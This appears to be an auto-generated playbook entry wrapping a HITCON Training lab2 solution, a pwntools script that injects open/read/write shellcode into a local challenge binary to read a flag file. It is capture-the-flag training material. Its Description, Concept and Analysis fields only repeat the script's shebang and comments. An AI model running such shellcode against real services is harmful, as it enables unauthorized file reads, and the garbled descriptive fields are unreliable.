# lab2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5AC68F76E64C1E26`
> Repository: bash-c/HITCON-Training-Writeup
> Original path: LAB/lab2/solve.py
> Source: https://github.com/bash-c/HITCON-Training-Writeup/blob/8a3e329d2f8a5ad1e0947a80bdde90d79e71d873/LAB/lab2/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

!/usr/bin/env python -*- coding: utf-8 -*- open返回的文件文件描述符存贮在eax寄存器里 open读取的内容放在栈顶

## Concept

!/usr/bin/env python -*- coding: utf-8 -*- open返回的文件文件描述符存贮在eax寄存器里 open读取的内容放在栈顶

## Objective

Use the documented lab2 script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- lab2
- miscellaneous
- Python

## Tools

python, pwntools

## Phases

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- open返回的文件文件描述符存贮在eax寄存器里 open读取的内容放在栈顶

**Expected:** The script's inputs and assumptions match the target.

### exploitation: lab2

Run the documented lab2 script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
__Auther__ = 'M4x'

from pwn import *
from pwn import shellcraft as sc
context.log_level = "debug"

shellcode = sc.pushstr("/home/m4x/HITCON-Training/LAB/lab2/testFlag")
shellcode += sc.open("esp")
#  open返回的文件文件描述符存贮在eax寄存器里 
shellcode += sc.read("eax", "esp", 0x100)
#  open读取的内容放在栈顶 
shellcode += sc.write(1, "esp", 0x100)

io = process("./orw.bin")
io.sendlineafter("shellcode:", asm(shellcode))
print io.recvall()
io.close()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `bash-c/HITCON-Training-Writeup`
- Path: `LAB/lab2/solve.py`
- Commit: `8a3e329d2f8a5ad1e0947a80bdde90d79e71d873`
- URL: https://github.com/bash-c/HITCON-Training-Writeup/blob/8a3e329d2f8a5ad1e0947a80bdde90d79e71d873/LAB/lab2/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
